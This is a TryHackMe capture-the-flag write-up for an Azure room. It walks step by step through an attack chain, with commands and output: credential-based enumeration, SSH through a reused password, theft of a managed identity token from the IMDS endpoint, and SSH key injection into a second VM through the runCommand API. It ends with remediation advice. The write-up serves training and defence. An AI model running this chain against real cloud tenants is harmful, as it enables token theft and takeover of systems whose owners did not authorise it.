---
tags:
  - CTF
  - TryHackMe
  - writeup
  - azure
  - cloud
  - imds
  - managed-identity
  - pentest
  - pivoting
  - rbac
  - ssh
  - linux-pivoting
difficulty: Medium
platform: TryHackMe
date: 2026-03-19
status: Pwned ✅
flags:
  flag: THM{75377005-67c0-4fe1-86ea-ccbbfcd54c7b}
---

# Azure B2C SOC Analyst — TryHackMe

# THM — Azure: B2C / SOC Analyst Room

**Room URL:** https://tryhackme.com/room/  
**Date:** 2026-03-19  
**Difficulty:** Medium  
**Category:** Cloud / Azure / Linux Pivoting  
**Flag:** `THM{75377005-67c0-4fe1-86ea-ccbbfcd54c7b}`

---

## Summary
Given a single compromised password and Azure credentials for a B2C tenant. Two VMs with public IPs visible. Goal: enumerate the environment, gain initial access, and pivot to the second VM.

**Credentials provided:**
| Item | Value |
|---|---|
| Username | `usr-03190602@tryhackmelabs.onmicrosoft.com` |
| Password | `Z*lnc8RY91#X'w+3` |
| TAP | `aN3L+R*pS#u5LpTE` |
| Found password | `WhereIsMyMind$#@!` |
| Tenant | `tryhackmelabs.onmicrosoft.com` |
| VM1 Public IP | `20.102.62.53` |
| VM2 Public IP | `104.211.21.90` |

---

## Recon & Enumeration

### Step 1 — Azure CLI Login
```bash
az login -u usr-03190602@tryhackmelabs.onmicrosoft.com -p "Z*lnc8RY91#X'w+3"
```

Successful. Subscription: **Az-Subs-B2C-1**, Tenant: **THM-B2C**

### Step 2 — Role Enumeration
```bash
az role assignment list --all \
  --assignee $(az ad signed-in-user show --query id -o tsv) -o table
```

**Result:** No role assignments — zero Azure RBAC permissions for our user.

> [!note] No RBAC Does Not Mean No Access
> Zero Azure RBAC roles does not mean the account is useless. Entra ID (Azure AD) permissions, group memberships, and resource-level access policies are separate from RBAC. Keep enumerating.

### Step 3 — User Enumeration
```bash
az ad user list -o table --query "[].{UPN:userPrincipalName, Name:displayName}"
```

**Notable accounts:**
| UPN | Name |
|---|---|
| breakglass@tryhackmelabs.onmicrosoft.com | breakglass |
| marcus@tryhackmelabs.onmicrosoft.com | Marcus |
| qa-breakglass@tryhackmelabs.onmicrosoft.com | qa-breakglass |

### Step 4 — Resource Enumeration
```bash
az resource list -o table
az vm list --show-details -o table
```

**VMs found:**
| Name | Public IP | Admin User |
|---|---|---|
| LinuxVM | 20.102.62.53 | azureuser |
| LinuxVM1 | 104.211.21.90 | tyler |

### Step 5 — Group Enumeration
```bash
az rest --method GET \
  --url "https://graph.microsoft.com/v1.0/groups" \
  --query "value[].{Name:displayName, ID:id}"
```

**Groups found:**
- `SOC LVL 1 Analyst`
- `SOC LVL 2 Analyst`

### Step 6 — Nmap
```bash
nmap -sV -p 22,80,443,3389,8080,8443 20.102.62.53 104.211.21.90
```

Port 22 open on both VMs. Password authentication enabled.

---

## Initial Access — LinuxVM

### Step 7 — SSH with Found Password
```bash
sshpass -p 'WhereIsMyMind$#@!' ssh azureuser@20.102.62.53 'id'
```

**Result:**
```
uid=1000(azureuser) gid=1000(azureuser) 
groups=1000(azureuser),4(adm),24(cdrom),27(sudo),30(dip),105(lxd)
```

Password reuse confirmed — compromised password also works as local VM SSH password.

> [!warning] Password Reuse is the Easiest Win
> Always try discovered credentials against every service — SSH, RDP, web apps. Cloud-provisioned VMs frequently reuse the same password across Azure AD and local OS accounts.

### Step 8 — Privilege Check
```bash
sudo -l
```

**Result:**
```
(ALL : ALL) ALL
(ALL) NOPASSWD: ALL
```

Full passwordless sudo — effectively root.

---

## Lateral Movement — LinuxVM → LinuxVM1

### Step 9 — IMDS Managed Identity Token
```bash
curl -s -H "Metadata:true" \
  "http://169.254.169.254/metadata/identity/oauth2/token
  ?api-version=2018-02-01
  &resource=https://management.azure.com/"
```

**Result:** Valid bearer token obtained for LinuxVM's SystemAssigned managed identity.
- `client_id`: `2fa72758-a680-4e51-a7d3-cd001eb9fb0a`
- `object_id`: `de5cacae-e170-4e78-9643-da1590fd08f6`

> [!tip] Always Check IMDS on Azure VMs
> From any shell on an Azure VM, hit `http://169.254.169.254/metadata/identity/oauth2/token`. If a managed identity exists, you get a bearer token with zero authentication. This should be your first move after landing on any Azure VM.

### Step 10 — SSH Keypair Generation on LinuxVM
```bash
sudo ssh-keygen -t ed25519 -f /root/.ssh/pivot_key -N ""
sudo cat /root/.ssh/pivot_key.pub
```

### Step 11 — Key Injection via Managed Identity runCommand

Used managed identity token to call Azure `runCommand` API against LinuxVM1:
```bash
curl -s -X POST \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "commandId": "RunShellScript",
    "script": [
      "echo <pivot_key.pub> >> /home/tyler/.ssh/authorized_keys",
      "chmod 600 /home/tyler/.ssh/authorized_keys"
    ]
  }' \
  "https://management.azure.com/subscriptions/$SUB/resourceGroups/$RG/
   providers/Microsoft.Compute/virtualMachines/LinuxVM1/
   runCommand?api-version=2023-03-01"
```

**Result:** `HTTP 202 Accepted` — operation queued successfully.

> [!important] runCommand is Async
> The `runCommand` API returns 202 Accepted immediately but the script executes asynchronously. Poll the operation URL or wait a few seconds before attempting SSH with the injected key.

### Step 12 — SSH Pivot to LinuxVM1
```bash
# From LinuxVM (both VMs in same /24 subnet)
sudo ssh -i /root/.ssh/pivot_key \
  -o StrictHostKeyChecking=no \
  tyler@104.211.21.90 \
  "id; hostname; cat /tmp/flag*"
```

**Result:**
```
uid=1000(tyler) gid=1000(tyler) groups=1000(tyler),4(adm),24(cdrom),27(sudo),30(dip),105(lxd)
LinuxVM1
THM{75377005-67c0-4fe1-86ea-ccbbfcd54c7b}
```

---

## Attack Path Summary
```
WhereIsMyMind$#@! (found password)
        ↓
SSH azureuser@20.102.62.53 (password reuse on VM local account)
        ↓
azureuser has NOPASSWD sudo + lxd group
        ↓
IMDS endpoint → managed identity bearer token
        ↓
runCommand API → injected SSH pubkey into LinuxVM1 authorized_keys
        ↓
SSH pivot LinuxVM → LinuxVM1 via internal subnet (10.0.0.0/24)
        ↓
THM{75377005-67c0-4fe1-86ea-ccbbfcd54c7b}
```

---

## Vulnerabilities / Misconfigurations

### 1 — Password Reuse on VM Local Accounts
The compromised Azure credential was also set as the SSH password for the VM local account. Common when VMs are provisioned with a shared or reused password.

**Remediation:** Disable password authentication on SSH entirely. Use SSH keys or AAD-brokered login only. Never reuse credentials across Azure identity and VM local accounts.

### 2 — Managed Identity Over-Privileged on Resource Group
LinuxVM's SystemAssigned managed identity had `runCommand` rights on LinuxVM1 (likely Contributor on the whole resource group). Any code running on LinuxVM could control every other resource in the group.

**Remediation:** Apply least-privilege to managed identities. A VM rarely needs `Microsoft.Compute/virtualMachines/runCommand/action` on peer VMs. Scope managed identity roles to the minimum required resource.

### 3 — NOPASSWD Sudo on Cloud VM
`azureuser` had unrestricted passwordless sudo. Standard Azure VM images do include sudo for the admin user but NOPASSWD all should be scoped or removed post-provisioning.

**Remediation:** Restrict sudo to specific required commands. Remove NOPASSWD after initial provisioning if not operationally required.

---


---

## Lessons Learned

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

**SSH key hygiene** — private keys with weak permissions or left in accessible locations enable lateral movement.

**Container security** — containers are not security boundaries. Always enumerate container networking and escape paths.

**Cloud enumeration** — start with identity and permissions. Even Reader access can reveal sensitive configurations and attack paths.

## Tools Used

- Azure CLI 2.84.0
- sshpass
- curl (direct ARM API calls)
- Kali Linux

## Comparison With Previous Room (Tapper)

| | Tapper | This Room |
|---|---|---|
| Entry point | Azure control plane | Direct SSH (public IP) |
| Initial access | Reader RBAC enum | Password reuse on SSH |
| Flag location | CustomScriptExtension | VM filesystem |
| Lateral movement | N/A | Managed identity runCommand |
| Key technique | RBAC Reader exposes secrets | Managed identity token from IMDS |

## Tags

`#azure` `#cloud` `#ssh` `#pivoting` `#managed-identity` `#imds` `#rbac` `#ctf` `#thm` `#pentest`

---

*TryHackMe — Azure B2C SOC Analyst | Pwned*
